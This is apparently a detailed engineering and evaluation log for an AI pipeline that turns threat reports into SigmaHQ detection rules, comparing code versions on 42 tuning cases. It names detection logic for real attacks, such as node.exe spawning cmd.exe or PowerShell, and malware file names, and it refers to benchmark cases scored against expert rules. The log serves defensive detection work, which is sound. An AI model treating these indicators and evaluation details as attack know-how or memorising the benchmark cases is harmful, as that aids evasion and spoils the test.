  `ScriptBlockText`, 175 SigmaHQ rules), Sysmon an alternate stream's contents (`create_stream_hash` `Contents`).
- **And the model does not use the labels as the list assumes.** Its vocabulary has no "file path" place, so it
  files file names under `file_content` (18 patterns in the rerun's arm C, e.g. `wermgr.exe`, `usersfiles.war`,
  `MoriyaStreamWatchmen.sys`) and a DLL name under `network_payload` (`ipv4.dll`, live check). File names are what
  `file_event` and `process_creation` record. In three of the 42 tuning cases (Moriya, CVE-2023-36874 fake
  `wermgr.exe`, Lace Tempest) the value the expert rule matches is such a pattern, and the adjusted version
  (`ad81dad`) would hide it from the rule writer. (Read from the expert rules to check the list, not to design it.)

**So:** the session does not run arm B as `ad81dad`. The fix proposed to the user: the attack-vector step names, for
each pattern, the SigmaHQ log source that records it (from the same two tables as the footprint), or none; code
checks the name against SigmaHQ's table and keeps no list of its own. A check against the rules' data, as the user
describes, instead of a list of labels.

## 2026-11-11 — Change 59, second adjustment (the user: "yes, do that, but let's work to do a run today"): each pattern's log source named by the model, checked against SigmaHQ's table; no list of places in code

Written before the code changes.

**The change (replacing the fixed list of places in the pipeline):**
1. The attack-vector step gives each candidate pattern a `log_source`: the SigmaHQ log source that records the
   pattern, written as for `primary_telemetry` and the footprint (from the same two tables), or `none` when no log
   source records it. `where` stays as it is (a description of where the string sits).
2. Code checks the name against SigmaHQ's table (Change 51's menu): each pattern records `log_source_on_table`.
3. The rule writer's list shows a pattern with its log source; a pattern the model marked `none` is left out, with a
   line saying how many; a pattern whose log source is not on SigmaHQ's table is shown with a note saying so (the
   model's claim is not supported by the rules' data, and the rule writer decides). A pattern with no `log_source` at
   all (an older answer) is shown as before.
4. The coverage check asks only for the patterns whose log source is on the table; the others are recorded apart.
5. `UNLOGGED_PLACES` leaves the pipeline. `rule_health` keeps its own measurement definition.

**The session's measure for Change 59, revised before the run:** the definition fixed on 2026-11-09 counts
`file_content` patterns as unlogged, and the check against SigmaHQ's data (entry above) found that label holds file
names, which are logged. So the mechanism is read on **patterns from the four places SigmaHQ's data has no
Windows/Linux field for** (request or response body, response header, network payload) that a rule uses: fewer in
B than in A. The old count (five places) is reported next to it. Also reported for B: patterns the model marked
`none`, and those whose log source is not on the table. The other measures, the gate and the decision rule are
unchanged.

**Order:** tests first; a 2-case live check; then the session, today if the Spark is free.

## 2026-11-11 — Third live check (`08df833`), and the two-version session started

**Built** on the combined branch (`08df833`, tests first; 1,248 pass): `normalize_signatures` checks each pattern's
`log_source` against SigmaHQ's table; the rule writer's list shows it, leaves out patterns marked `none` and notes a
source SigmaHQ does not use; the coverage check asks only for patterns whose source is on the table. The fingerprint
test of Change 51 ignores only the new `log_source` parts and still matches: nothing else in the attack-vector prompt
changed. On `main` (`90421f8`): `rule_health` counts the revised measure (the four places) and the model's own
answers.

**Live check** (the same 2 cases, 00:45 to 00:49 EST; `eval/results/c61_livecheck3.jsonl`, CITABLE): the model
named a log source for every pattern; 5 of 6 marked `none` (the IOCTL and function names, and `ipv4.dll`, which is
arguably wrong: a loaded DLL is recorded by `image_load`), 1 `process_creation`; none off the table. Review returned
2 of 2 and 2 of 3 rules, 1,014 and 924 answer tokens (first check 1,708 and 1,337). Still: the CVE case's first rule
matches `IOCTL_KS_PROPERTY` in `CommandLine` (taken from the indicators, not the pattern list) and names the driver as
a program (`\mskssrv.exe`). That is the model's choice; nothing in code prevents it, by the user's rule.

**The session** (plan of 2026-11-10, measures revised above): A `21f8cad` (`main`; its pipeline unchanged since),
B `08df833`; started in the Terminal panel at about 00:55 EST, one case and one request at a time; outputs
`eval/results/c61pkg_{A-main,B-combined}.jsonl`, log `SigmaAssistant-arms2/session.log`.

## 2026-11-11 (morning) — The session stopped at case 19 when the desktop app relaunched; resumed detached

**What happened:** at 02:46:27 EST the desktop app relaunched itself ("Preparing to relaunch" in the power log, an
update); the same second the session's `caffeinate` died, and with it the Terminal panel tab and the script. No
"stopped" line was written because the script itself was killed. 18 of the 42 cases are written in each arm
(`c61pkg_*.jsonl`, both CITABLE so far); arm A's case 19 was in its first regeneration and is lost unwritten, to be
run again from its start. Nothing in the rows is affected: the harness writes a case only when it has finished.
The memory notes had said since 2026-10-15 to start long runs detached, because an app restart kills panel tabs;
this session was not. **Disclosed:** while finding the cause, the two arms' `summarise` outputs over those 18 cases
were displayed; the decision rule was fixed before the run, and no decision is taken on a partial session.

**Resumed** at about 10:15 EST, the Spark free: the script now takes `START` (the case count to resume at; the same
rotation of which arm goes first), started with `nohup` and in the background, so an app restart cannot stop it.

## 2026-11-11 (late morning) — The reading of the session's mechanisms built while it runs, before its rows are read (`eval/change_measures.py`)

**Why:** the plan (2026-11-10, "towards one") reads each change's mechanism from arm B's records. Three of them
(review's answer tokens, rules per case, prompt tokens per step) had no committed code, and numbers come only from
committed code. Built at about 11:00 EST with the session at case 28 of 42; neither arm's `c61pkg_*` rows were
opened.

**The tool** (tests first, 11, on rows built in the test; no model). B minus A on the paired cases, with a
bootstrap 95% CI (`compare_runs.continuous`). Counts are over the same cases.
- **Change 57:**
  - cases regenerated (the rule writer called more than once) and the recorded reason (A's code does not record
    it);
  - patterns holding a backslash that the coverage check checked, those it found, and those it reported missed
    although a final rule's detection holds them (backslashes removed on both sides, as `rule_health` compares;
    the row's check is the one run on the final reviewed rules);
  - attack-vector answers: ok, salvaged, or failed.
- **Change 59:** rules per case.
- **Change 60:** review's answer tokens per case (every review call); rules put back by Change 55's check; rules
  review returned out of those it was given.
- **Change 61, reported:** attack-vector and analysis prompt tokens per case.
- **Also:** seconds per case.

The "do not use" hits and the patterns from the four places stay with `rule_health`; the gate stays with
`compare_arms` and `footprint_measures`.

**Checked on rows already read, not the session's.** On the rerun's arm C, the tool gives:
- 30 backslash patterns checked and 8 found, and 19 rules put back: the counts Change 57's and Change 60's plans
  cite from one-off readings.
- A count added now (descriptive, before the session's rows are read): 4 of the patterns the check reported missed
  are held by a final rule's detection. The rerun's arm B gives 4 as well.

## 2026-11-11 (afternoon) — The two-version session's result: both CITABLE; the gate holds; three of the four changes' mechanisms moved, Change 59's count of unlogged patterns did not

**The session** (plan 2026-11-10, "towards one"; started 2026-11-11 00:50, stopped at case 19 by the app's relaunch at 02:46,
resumed 10:11, finished 12:37 EST): A = `main` `21f8cad`, B = `change61-code-in-place` `08df833` (Changes 57, 59, 60
and 61 on `main`). The 42 Windows/Linux tuning cases, one case at a time, one request at a time.
`eval/results/c61pkg_{A-main,B-combined}.jsonl` (local, as every run's rows).

**Both CITABLE** (`summarise`, every gate passes; 0 errors, 0 failed calls, 0 refused). One answer in A was cut at
the output limit, none in B.

**The gate, B against A** (`compare_arms`, paired, bootstrap 95% CI; `footprint_measures`):

| | A | B | B − A | 95% CI |
|---|---|---|---|---|
| S1r (first rule runs) | 1.000 | 1.000 | 0 | – |
| S3u | 0.333 | 0.405 | +0.071 | [0.000, +0.167] |
| S5u | 0.241 | 0.218 | −0.023 | [−0.098, +0.049] |
| M2: cases with a parent-process rule | 19 | 21 | only A 5, only B 7 | exact McNemar p = 0.774 |

No gated score is lower with its interval entirely below 0, and M2 is not lower: **the gate holds.** S3u's interval
touches 0, so no rise is claimed; on the scope neither arm is above chance (A 14/42, p = 0.260; B 17/42, p = 0.052,
18 needed). S5u in B (0.218) is below chance (0.234), as in arm C of the rerun (0.225).

**Each change's mechanism, from the rows** (`eval/change_measures.py` `5deff1c`, built before the rows were read;
`eval/rule_health.py`; summaries `eval/results/change_measures_c61pkg.json`, `rule_health_c61pkg.json`,
`footprint_measures_c61pkg_A_vs_B.json`):
- **Change 57 (the checks do what they say): moved.**
  - "do not use" hits: A 18 (3 in a detection, 15 only elsewhere), **B 0**;
  - cases regenerated: A 28 (reason not recorded by A's code), B 15 (14 for unused patterns, 1 for a "do not use"
    hit);
  - backslash patterns: checked A 22, found 4; B 24, found 8; **reported missed although a final rule holds them:
    A 7, B 0**;
  - attack-vector answers: A 41 ok, 1 failed (empty vector); B 41 ok, **1 salvaged**, 0 failed.
- **Change 59 (a rule for each step the report shows, in the log that records it): rules per case moved; the
  unlogged-pattern count did not.**
  - rules per case **4.69 → 3.33** (−1.36, CI [−1.95, −0.81]; B fewer in 23 cases, more in 4); 197 → 140 rules;
    cases with at least as many rules as tactics 31 → 16;
  - **patterns from the four places SigmaHQ's data has no field for, used by a rule: A 15, B 18 — not fewer** (the
    measure revised before the run, log 2026-11-11). In B the model marked 23 patterns as recorded by no log source,
    and those were left out of the rule writer's list; which channel brings such strings to the rules is not
    measured. A reading of the tool's breakdown: 7 of B's pattern-field pairs from these places are host names or
    addresses in a network-connection field (`DestinationHostname` 6, `DestinationIp` 1), which that log records;
    A has 3.
  - also: rules in a field SigmaHQ never uses with the log source 5 → 9 (of 196 and 138); exclusions 2 → 0;
    parent-process field 27 of 197 → 27 of 140.
- **Change 60 (review returns its findings and only the rules it changes): moved.**
  - review's answer tokens per case **3,174 → 1,500** (−1,674, CI [−2,169, −1,207]; B lower in 37 of 42);
  - rules put back by Change 55's check **23 in 8 cases → 2 in 2 cases**;
  - review returned **96 of the 140 rules** it was given (0 unreadable answers).
- **Change 61 (the page read in its order, each text once), reported:** attack-vector prompt tokens per case −405
  (CI [−646, −190]); analysis prompt tokens −510 (CI [−778, −261]). The corpus did not move (frozen).
- **Also:** seconds per case 177 → 132 (−46, CI [−72, −25]); tokens per case 59,631 → 49,961.

**Disclosed:** the four changes' effects on the scores cannot be separated, only their mechanisms (CH7 42).

**Real-attack check through B `[DEMO]`** (after the run, as planned; one run per report, not a rate;
`eval/results/c61pkg_check_B-combined.jsonl`, CITABLE; `eval/rules_on_recording.py`, the same with
`--before-review`): **neither attack is caught, before or after review.**
- **React2Shell** (2 rules): the footprint is right (`node.exe` starts `whoami.exe`; `node.exe` starts PowerShell),
  and rule 1 holds the expert's logic (`ParentImage` ends in `\node.exe`, `Image` in `\cmd.exe` or
  `\powershell.exe`). But it joins that selection with two others under `all of selection_*`: `Image` ends in
  `\node.exe`, and the command line holds `execSync` or `spawnSync`. One process cannot be both `node.exe` and
  `cmd.exe`, so the rule can never match. Rule 2 matches `node.exe` itself starting, which the recording does not
  hold. This is the failure B of the rerun showed on 2026-11-09. On 2026-11-10 the rerun's arm C (now `main`)
  caught this recording.
- **Grixba** (3 rules): the analysis names Grixba and both of its file names (`GT_NET.exe`, `GRB_NET.exe`, in its
  indicators), but the footprint's three steps are the intrusion's start (`explorer.exe` starts `EarthTime.exe`;
  `MSBuild.exe` starts SectopRAT; `MSBuild.exe` writes `WakeWordEngine.dll`). The rule writer wrote one rule per
  step and none for the tool, whose scan is the expert's event. One rule matches the malware family's name in a
  command line. On 2026-11-10 `main` missed this recording too.

**Decision rule, as fixed:** the gate holds, so the four are merged into `main` together; the user decides. Change
59's second mechanism did not move and is named here, and the user decides whether Change 59 stays. Not decided,
only seen (one report each):
- a rule whose selections cannot all hold at once is accepted, because every check reads a rule's form;
- the footprint can leave out the step the report is named for while the analysis holds it.

## 2026-11-11 (evening) — Changes 57, 59, 60 and 61 merged into `main` (the user: "merge all four")

**Merged** as `4c8023e` (`change61-code-in-place` at `08df833`, which holds the four). `backend/` is identical to
what version B ran in the session. The branches `change57-checks`, `change59-evidence-rules`, `change60-review-edits`
and `change61-code-in-place` are all in `main` now.

**One test changed, as the freeze said it would.** The freeze test also checked that today's reader gives the frozen
verdicts. That held only while `main` had the old reader. With Change 61's reader exactly one case is judged
differently: `6d5b8176`, the case named before the merge (entries of 2026-11-10), now under 2,000 characters. The
freeze keeps it. The test now checks that:
- the freeze judged every case;
- today's reader differs from its verdicts only in that case;
- the selection made with the freeze is the frozen one.

A one-off check after the merge: the corpus is still 303 cases, and the seed-0 sample's 42 Windows/Linux tuning
cases are the session's, in the same order. Suite: 1,264 pass.

**The user, on the result:** "the analysis part is working fine, it is understanding the attacks but it is the rule
writer that we are having a lot of problems". What the next change is: not decided.

Not pushed.

## 2026-11-11 (evening) — Where the attack is lost between the analysis and the rules: definitions fixed before the reading (the user: "measure first")

**Why:** the user's view after the session: "the analysis part is working fine, it is understanding the attacks but
it is the rule writer that we are having a lot of problems". So far that rests on three reports read closely
(ActiveMQ in four runs, React2Shell, Grixba). This measures it on the 42 Windows/Linux tuning cases, on the version
now on `main`: the session's B rows (`eval/results/c61pkg_B-combined.jsonl`). It is post-hoc and descriptive. The
rows exist and their scores and rule health have been read, but this measure has not been computed. Tool
`eval/handoff_funnel.py`, tests first; no model.

**What the rule writer is given,** rebuilt from the row with the pipeline's own formatting, as `stage_generate`
builds its prompt:
- the vector summary;
- the candidate patterns as shown (the first 10; since Change 59, those marked as recorded by no log source left out);
- the footprint steps;
- the indicators and the attack summary;
- the techniques and the analysis's log-source suggestions;
- the "do not use" list, counted apart.

The retrieved SigmaHQ rules and notes are not saved. A value that reaches the writer only through them counts as not
given, and a value in a rule that was never given is counted apart.

**Unit 1, the expert's values.** These are the (field, value) pairs of the expert rule's detection as S5v extracts
them (exclusions skipped). A value is judged when it has at least 3 characters after a leading path separator is
dropped. "In a text" is a lower-cased substring (`diagnose_detection.grounded`); "in a rule" is S5v's
`value_matches` against the rule's values, in any field. Each value the report holds gets the furthest step it
reaches:
- **a. not given:** in the report, not in what the writer is given;
- **b. given, not written:** in no rule the writer wrote, which means the last answer before review
  (`pre_review_rules`) or, when regenerated, the first answer's final rules (`first_pass_rules`);
- **c. written, then lost:** split into removed by review, and in the first answer only;
- **d. in a final rule** (any rule), and of those, in the first rule.

How a value was given is split too: as a candidate pattern, in a footprint step, as an indicator, only in a
description (vector summary, quotes, summary, techniques, suggestions), or only in the "do not use" list. Values the
report does not hold are counted apart, with those in a final rule anyway.

**Unit 2, the expert's log source** (its category; with no category, its product and service):
- named in what the writer is given (a suggestion, the primary telemetry, a footprint step's log source, a shown
  pattern's log source);
- the log source of some final rule;
- the first rule's.

**Unit 3, the parent process,** for the cases whose expert rule has a field starting with `Parent`:
- given: a footprint step that starts a program, in `process_creation`;
- written: a rule the writer wrote with a `Parent` field;
- final: a final rule with one;
- the expert's parent value in a final rule's `Parent` field.

**The reading, fixed now:** the user's view predicts that, of the expert values the report holds, more are lost at
the writer or after it (b + c) than before it (a). Counts are given over all cases and per case, with no test (one
run, descriptive). The 3 contamination-flagged cases are included and listed apart.

**Not measured here:** whether a value that reaches a rule sits in logic that can match. React2Shell's rule held the
right values and can never fire; that is the question for a logic check.

## 2026-11-11 (evening) — Where the attack is lost: of the expert values the report holds, 19 are lost before the rule writer and 44 at it; 29 of those 44 had been given to it as indicators

**Tool:** `eval/handoff_funnel.py`, with definitions in `5316512`, committed before the tool; tests first, 14. One
split was added after the first output was seen: the defined "how given", broken down by step (`given_by_step`).
The run is the merged version's 42 tuning rows (`c61pkg_B-combined.jsonl`); summary and per-case lists in
`eval/results/handoff_funnel_c61pkg_B.json`. Post-hoc, descriptive, one run.

**The expert's values:**
- **228 values; 6 too short to judge; 87 in the report; 135 not in it.** The 135 are out of reach for any reading
  of these reports; 4 of them are in a final rule anyway.
- **Of the 87 the report holds:**

  | furthest step reached | values |
  |---|---|
  | not given to the writer | 19 |
  | given, not written | 44 |
  | removed by review | 0 |
  | first answer only (lost at the regeneration) | 0 |
  | in a final rule (11 of them in the first rule; 2 without having been given) | 24 |

- **The user's view holds on this measure:** 44 values are lost at the writer against 19 before it. By case, 17
  cases lose a value at the writer and 11 before it, of the 26 cases whose report holds an expert value. Review and
  regeneration lose none.
- **How the lost ones had been given:** as an indicator 29, in a footprint step 6, as a candidate pattern 5, only in
  a description 3, only in the "do not use" list 1. **Of the values given as indicators, 3 of 32 reach a final
  rule; as candidate patterns 12 of 17; in footprint steps 7 of 13.** The writer uses the patterns and the
  footprint and largely not the indicator list, as measured on 2026-10-05 (CH4 §4.3: 35 of 609 indicators in the
  first rule).
- **Concentrated:** two cases whose expert rule is a list of file paths hold 16 of the 44 (CVE-2021-31979 by
  Sourgum, 9; ScreenConnect SlashAndGrab, 7; all given as indicators). Without them, 28 are lost at the writer
  against 19 before it.

**The expert's log source:**
- named in what the writer is given in 32 of 42 cases;
- the log source of some final rule in 29, all of them among the 32;
- the first rule's in 18.

So 10 cases lose it before the writer, 3 at the writer, and 11 have it in a rule other than the first.

**The parent process** (8 expert rules use a parent field):
- the footprint has a step starting a program in `process_creation` in all 8;
- a rule the writer wrote has a parent field in 4, and a final rule in 4;
- the expert's parent value is in a final rule's parent field in 2.

**What this does not say:** whether a value in a rule sits in logic that can match; the retrieved SigmaHQ rules
were not saved; one run of one version. The next change is not decided. Where values die at the writer, the record
points at the indicator list: given there, they are rarely used; given as a pattern or a footprint step, mostly
they are.

## 2026-11-11 (night) — Change 62 planned (the user: "yes, plan it"): one evidence list for the rule writer, with the analysis's indicators in it, each with its log source; approved (the user: "yes, build it"), not built yet

**Why** (the hand-off measure, entry above): of the expert values the report holds, 44 are given to the rule
writer and not written, 29 of them given only as indicators. Given as candidate patterns, 12 of 17 reach a final
rule; in footprint steps, 7 of 13; as indicators, 3 of 32. The writer gets the two lists differently:
- the candidate patterns as a list near the top of its prompt, each with where it is seen, the log source that
  records it and its quote;
- the indicators as a JSON dump under "Extracted Threat Indicators", after the attack summary;
- and its instruction 3 says to prefer the candidate patterns "over other strings from the text".

**The change:**
1. **The analysis names each indicator's log source:** a SigmaHQ log source from the two tables it already gets
   (its part 3), written as the patterns' are (a category, or `product/service`), or `none` when no log records it.
   Code checks the name against SigmaHQ's table with Change 51's function and records whether it is on it, as
   Change 59 did for the patterns. No list in code.
2. **One evidence list replaces the candidate-pattern block and the indicator dump in the rule writer's prompt.**
   - Numbered items (E1, E2, …), each with the string, what it is (where it is seen, for a pattern; its type, for
     an indicator), the log source that records it, and the quote or context.
   - The attack-vector stage's patterns come first, then the indicators. An indicator that is the same string as a
     pattern (case and backslashes ignored) is one item.
   - Items marked `none` are left out and counted, as Change 59 does now; an item whose log source is not on
     SigmaHQ's table says so; a pattern marked `inferred_from_class` keeps its mark.
   - The limits stay: 10 patterns, the analysis's indicators as now.
3. **Instruction 3 is rewritten.**
   - An item the report supports and a log records should be matched by a rule, in the field of its log source
     that holds it.
   - Items of the same kind in the same log source may share one rule as a list of values.
   - An item left out gets one line under `### Notes`: its number and why.
   - "Prefer the candidate patterns … over other strings" goes. Instruction 7 (no minimum number of rules; nothing
     ANDed across steps) stays; instruction 12 refers to the evidence list instead of "the extracted indicators".
4. **Recorded** per case: the items given (where from, log source, on the table or not), those a final rule holds
   (code, as `indicator_use` does), and the item numbers the Notes give a reason for.

**Not changed:** the attack-vector stage, the footprint and instruction 2b, the coverage check and its triggers
(patterns only), review (which still gets the indicators as now), the analysis's other parts.

**Not in this change:**
- **The logic check proposed earlier.** A probe today (ad hoc, not cited) finds no rule whose condition requires
  one field to hold two values that cannot both hold, in 735 rules of the last two sessions. React2Shell's rule
  passes too: its first selection also allows `OriginalFileName` or `Product` of node, which a renamed node running
  as `cmd.exe` would satisfy. The rule fails on what it means, not on its form, so a check on form would have
  caught nothing here. Not planned.
- **The parent process** (given in 8 of 8, written in 4) and **the first rule's log source** (in some rule 29, in
  the first rule 18): other changes.

**Measures, fixed now:**
- **Offline:** tests first; the prompt fingerprint test changes only where the replaced blocks were.
- **Live check:** 2 tuning cases on the branch: CITABLE, the list in the prompt, the analysis's log sources read,
  the Notes' reasons parsed.
- **The session:** two versions interleaved one case at a time on the 42 tuning cases, one request at a time,
  about 5 hours. A = `main`; B = A + Change 62.
- **Mechanism (primary):** of the expert values the report holds (the hand-off measure's unit 1; the same values in
  both versions, as the reports are the same), those in a final rule, paired by value, exact McNemar: **must rise
  at p < 0.05.** Values cluster by case, which the test does not allow for: disclosed, and also reported without
  the two file-list cases and per case (cases with more against fewer values in a final rule, exact sign test).
- **Mechanism (secondary, descriptive):** values given and not written; of values given from the indicators, the
  share in a final rule.
- **No harm (gate):** S1r, S3u and S5u paired, bootstrap 95% CI not entirely below 0; cases with a parent-process
  rule not lower at exact McNemar p < 0.05.
- **Watched, reported with the result:** rules per case; rule health's share of values in the report, and fields
  SigmaHQ never uses; S5v precision. More strings in rules can mean broader or noisier rules.
- **Keep Change 62 if** the primary rises and the gate holds. Otherwise it is not merged, and the records show
  where (items given, written, reasons in the Notes).
- **After the run `[DEMO]`:** React2Shell and Grixba through B, their rules on the recordings. Grixba's two file
  names are among its indicators.

**Order:** after the user's OK: build offline on its own branch and checkout (tokenizer link), the live check, the
session, the reading.

## 2026-11-11 (night) — Change 62 built offline, on branch `change62-evidence-list` (`1f3bee3`); not run

**Built** (tests first, 17 new; the branch's suite 1,291 pass, 4 skipped where the saved pages are absent). In its own
checkout, `../SigmaAssistant-c62`, with the tokenizer linked:
- **The analysis names each indicator's log source.** Part 1 of its prompt asks for `log_source` in the words the
  attack-vector stage uses for patterns. `normalize_indicators` checks the name against SigmaHQ's table with the
  patterns' function and records `log_source_on_table`.
- **One evidence list** (`backend/pipeline/evidence.py`):
  - numbered items, the patterns first (at most 10 not marked `none`), then the indicators not marked `none`;
  - a string that differs only in case and backslashes is one item;
  - each item says what it is, the log source that records it (or that SigmaHQ's rules do not use it), and its quote
    or context; a pattern inferred from the kind of attack keeps that mark;
  - items marked `none` are left out and counted.

  In the rule writer's prompt it replaces the candidate-pattern block and the JSON of the indicators. Review still
  gets the indicators as before.
- **Instruction 3** asks for a rule on each item the report supports and a log records, in the field that holds it;
  items of one kind in one log source may share a rule; an item left out gets a line under Notes,
  `E<number>: <why>`. Instructions 2, 7 and 12 point at the list. "Prefer the candidate patterns" is gone.
- **Recorded** per case (`evidence_list`): the items given, those a final rule holds (the matching
  `indicator_use` uses), how many were left out, and the reasons by item number. On `main` (`0f6e8db`), the
  harness keeps the record in the row, and the hand-off measure reads such rows from it: only the listed items count
  as given. Its result on the session's rows is unchanged.

**Eight older tests changed, only where they pinned what this change replaces:**
- the heading "Candidate patterns" (Changes 48, 54, 26);
- the prompt's `payload_signatures` slot (Change 59);
- instruction 3's wording (Change 48);
- the indicators block and instruction 12 (Change 40);
- the start of the analysis's "each indicator needs" sentence (Change 53).

Each now checks the same point in the new wording.

**Seen while building** (a one-off count with the branch's list on the session's rows; not cited): **the list has a
median of 14 items per case, but more than 30 in 12 of the 42 cases, at most 79** (Turla Group Lateral Movement).
The analysis's own `none` marks will shorten it. A reason line per item left out could make the answer long in such
cases. So the live check runs the first two tuning cases as before (CVE-2024-35250, Defrag Deactivation), **plus
the case with the longest list**, and reads the answer's length and whether it was cut.

**Next:** the live check (Spark, VPN), then the two-version session (A `main`, B the branch).

## 2026-11-11 (night) — Change 62's live checks: CITABLE twice; the list reaches the rule writer; three gaps in the record fixed

**Live check 1** (`1f3bee3`; three tuning cases: CVE-2024-35250 and Defrag Deactivation as usual, plus Turla Group
Lateral Movement, the case with the longest list on the session's rows; `eval/results/c62_livecheck.jsonl`):
CITABLE, 0 errors, no answer cut.
- The analysis named a log source for every indicator, each on SigmaHQ's table or `none` (6 and 9, 10 and 3, 30
  and 7).
- Items given: 6, 10 and 30; in a final rule: 4, 4 and 6.
- Turla's list had 30 items, not 79: this time the analysis listed 37 indicators and marked 7 `none`. The writer's
  answer was 1,469 tokens.
- **No candidate pattern reached the list in any of the three:** the attack-vector stage marked every pattern
  `none`, including file names seen in file content (`NATO position on Syria.scr`). That is Change 59's stage, not
  changed here; the list held indicators only.
- **Two gaps in the record:** the writer gave reasons for ranges (`E18-E20: …`), which the parser read as the first
  number only; and the row did not keep the writer's notes. Fixed in `72c4694`, tests first.

**Live check 2** (`72c4694`, the same three cases, `c62_livecheck2.jsonl`): CITABLE, none cut; the writer's answers
1,086, 1,182 and 2,153 tokens.
- Items given: 11, 4 and 30; in a final rule: 8, 4 and 8.
- **A third gap, seen in the notes now kept:** the writer explains items in another form, `- E5 (\`X\`) is not
  directly detectable via process creation logs …`, with no colon, which the parser did not read. Fixed in
  `e238bf5`, tests first.
- Re-read with it on the saved notes: **every item given is in a final rule or named in the notes, except 5 of
  Turla's 30.**
- A reading of the notes, not measured: the reasons are about where a string is logged ("an API call, not a
  command-line parameter"; an MD5 hash "requires file_executable_detected log source").

**Not shown by the checks:** whether expert values reach the rules more often. That is the session's measure.

**Next:** the two-version session. A = `main`, B = the branch at `e238bf5`.

## 2026-11-11 (evening) — Change 62's two-version session started (the user: "start the run")

Started at 17:36 EST, detached (`nohup caffeinate -i …/SigmaAssistant-arms3/run_session.sh`, its own process group)
with the Spark free (no model loaded) and the laptop on power.
- **A** = `main` at `0caaf57`: the same backend as `4c8023e`, the merge of Changes 57, 59, 60 and 61.
- **B** = `change62-evidence-list` at `e238bf5`.

The 42 Windows/Linux tuning cases, one case at a time, one request at a time, rotating which version goes first.
Outputs `eval/results/c62pkg_{A-main,B-c62}.jsonl`; log `SigmaAssistant-arms3/session.log`. About 5 hours. The
measures are those of the plan (2026-11-11 night). Nothing is read before both versions are done.

## 2026-11-11 (night) — Change 62's session finished; the tool for its primary measure built before that measure was read

**The session** finished at 21:37: 42 rows in each version, no errors. Both are CITABLE (`summarise`). One answer was
cut at the output limit in A, none in B.

**Read so far:** the summaries and the gate (`compare_arms`, `footprint_measures`); the result goes in its own entry.
**Not read:** the primary and the secondary measures. No committed tool paired the two versions value by value, so
one was built now, tests first, before those rows were read:
- `eval/handoff_compare.py` (tests: `tests/test_handoff_compare.py`, 8 tests). It reads the plan's measures:
  - **primary:** the expert values the report holds, those in a final rule, A against B, paired by value, exact
    McNemar (`compare_runs.mcnemar`), also without named cases (`--without`) and per case (cases with more against
    fewer values in a final rule, exact sign test, ties left out);
  - **secondary, per version:** values given and not written; of the values given as an indicator, those in a
    final rule;
  - **B's record:** items given, in a final rule, with a reason in the Notes only, neither.
  - The unit is the hand-off measure's unit 1, read through `case_funnel`. A value is in the report or in a final
    rule from the report and the final rules alone, so A's rows (no record) and B's (with one) are read alike.
- `eval/handoff_funnel.py`: its loading moved into `load_rows` and `funnel_cases`, which both tools use. Its output
  on the last session's rows is byte-identical to `handoff_funnel_c61pkg_B.json`.
- Suite: 1,288 pass.

The two cases read apart are the plan's file-list cases: `ad7085ac` (Sourgum) and `05164d17` (ScreenConnect
SlashAndGrab).

## 2026-11-11 (night) — Change 62's result: the gate holds; the primary did not rise (28 → 32 of 87 values, p = 0.42); not merged by the plan's rule — the user decides

Rows `eval/results/c62pkg_{A-main,B-c62}.jsonl`, both CITABLE (entry above). A = `main` at `0caaf57`; B = A +
Change 62 (`e238bf5`).

**Primary** (`eval/handoff_compare.py` `6efb255`, built before these rows were read; summary
`eval/results/handoff_compare_c62pkg.json`): of the expert values the report holds, those in a final rule.

| | paired values | A | B | only A | only B | exact McNemar |
|---|---|---|---|---|---|---|
| all 42 cases | 87 | 28 | 32 | 5 | 9 | p = 0.424 |
| without the file-list cases `ad7085ac`, `05164d17` | 70 | 24 | 31 | 2 | 9 | p = 0.065 |

- **Per case**, cases with values the report holds (exact sign test, ties left out): all 26: more in B 6, fewer 4,
  same 16, p = 0.754. Without the two: 24: more in B 6, fewer 2, same 16, p = 0.289.
- **The primary does not rise at p < 0.05**, with or without the two cases. No value was unpaired.
- `[DISCLOSE]` The values cluster by case, which McNemar does not allow for (stated in the plan). The per-case test,
  which does, agrees.

**The same code twice (post-hoc, descriptive).** A's backend is the last session's B: no difference under
`backend/` between `08df833` and `0caaf57`. On the same 87 values, that run had 24 in a final rule
(`handoff_funnel_c61pkg_B.json`) and this one 28. The difference between two runs of the same code is as large as
B's gain over A, so one run per version cannot tell a change of this size from run-to-run variation.

**Gate** (`compare_arms`, paired, bootstrap 95% CI; `footprint_measures`, summary
`eval/results/footprint_measures_c62pkg_A_vs_B.json`):

| | A | B | B − A | 95% CI |
|---|---|---|---|---|
| S1r (first rule runs) | 1.000 | 1.000 | 0 | – |
| S3u | 0.405 | 0.452 | +0.048 | [−0.048, +0.143] |
| S5u | 0.265 | 0.288 | +0.023 | [−0.060, +0.110] |
| M2: cases with a parent-process rule | 15 | 16 | only A 5, only B 6 | exact McNemar p = 1.000 |

No gated score has its interval entirely below 0, and M2 is not lower: **the gate holds.** No rise is claimed.

**Secondary (descriptive, `handoff_compare`):**
- values given to the writer and not written: A 38, B 31;
- values given as an indicator, of those in a final rule: A 7 of 31, B 8 of 29. The last session's 3 of 32 (the
  funnel entry) was one run of A's code; this run of the same code gives 7 of 31.

**Watched** (`compare_arms`; `rule_health`, summary `eval/results/rule_health_c62pkg.json`; `diagnose_detection`):
- **rules per case 3.36 → 4.21** (+0.857, CI [+0.405, +1.357]); 141 → 177 rules; median 3 → 4, max 6 → 10;
  cases with at least as many rules as tactics 16 → 24.
- **values (6+ characters) in the report:** all rules 276/406 = 0.68 → 325/520 = 0.62; first rules 64/108 = 0.59
  → 59/110 = 0.54. B's rules hold 195 values that are not in the report, A's 130.
- fields SigmaHQ never uses with the log source: all rules 8/139 → 13/174; first rules 6/42 → 4/41.
- rules that run: 141/141 → 176/177; first rules 42/42 in both.
- S5v precision, first rule, log source right (not paired: 17 cases in A, 19 in B): 0.069 → 0.209.
- Not a measure of this plan, not claimed: S5vu 0.043 → 0.090 (+0.047, CI [+0.011, +0.092]); a parent-process
  field in the first rule 6/42 → 12/42.

**B's evidence list** (`handoff_compare`'s record reading): 812 items given over 42 cases, 704 from the
indicators and 108 from the patterns. The patterns reached the list here, unlike in the live checks' 3 cases.
- 346 items are in a final rule; 325 are not but have a reason in the Notes; 141 have neither, in 19 cases.
- 69 items were left out as recorded by no log source.
- So the writer accounts for most items but not all: instruction 3's "one line for each item left out" is not
  always followed.

**Which values moved** (ad hoc listing from the same tool's case results; not cited):
- Of the 9 only in B, 5 had been given to A's writer as indicators and not written. 2 of the 9 are in
  contamination-flagged `994cac2b`.
- Of the 5 only in A, 3 are in the file-list cases (Sourgum 2, ScreenConnect 1). B gave them as indicators and did
  not write them.

